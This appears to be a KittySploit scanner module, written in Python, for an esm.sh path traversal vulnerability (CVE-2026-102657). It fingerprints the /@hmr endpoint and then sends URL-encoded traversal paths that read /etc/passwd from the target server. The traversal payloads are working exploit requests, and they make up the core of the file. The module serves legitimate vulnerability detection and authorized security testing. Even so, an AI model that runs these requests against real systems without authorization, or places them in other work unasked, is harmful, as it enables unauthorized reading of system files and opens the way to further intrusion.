#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""esm.sh web handler path traversal < v137_7 (CVE-2026-102657)."""

from __future__ import annotations

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client

_HMR_MARKERS = ("createHotContext", "watchers", "registry")
_TRAVERSAL_PATHS = (
    "/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "/%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
)


class Module(Scanner, Http_client):
    __info__ = {
        "name": "esm.sh CVE-2026-102657 path traversal detect",
        "description": (
            "Detects CVE-2026-102657 on self-hosted esm.sh: HMR surface "
            "then URL-decoded path traversal to /etc/passwd."
        ),
        "author": ["KittySploit Team"],
        "severity": "high",
        "cve": "CVE-2026-102657",
        "references": [
            "https://github.com/esm-dev/esm.sh/security/advisories/GHSA-g3c2-rjq2-c763",
            "https://nvd.nist.gov/vuln/detail/CVE-2026-102657",
        ],
        "tags": ["web", "scanner", "esm-sh", "lfi", "cve-2026-102657", "kev"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 3,
            "reversible": True,
            "approval_required": True,
            "produces": ["risk_signals", "exploit_paths"],
        },
    }

    def _esm_surface(self) -> bool:
        r = self.http_request("GET", "/@hmr", allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            return False
        ct = str(r.headers.get("Content-Type", "")).lower()
        body = r.text or ""
        if "javascript" not in ct:
            return False
        return all(m in body for m in _HMR_MARKERS)

    def run(self):
        if not self._esm_surface():
            return False
        for path in _TRAVERSAL_PATHS:
            r = self.http_request("GET", path, allow_redirects=False)
            if not r or int(r.status_code or 0) != 200:
                continue
            if re.search(r"root:[x*]:0:0:", r.text or ""):
                self.set_info(
                    severity="high",
                    cve="CVE-2026-102657",
                    reason="esm.sh path traversal exposes /etc/passwd",
                    path=path,
                    confidence="high",
                )
                return True
        return False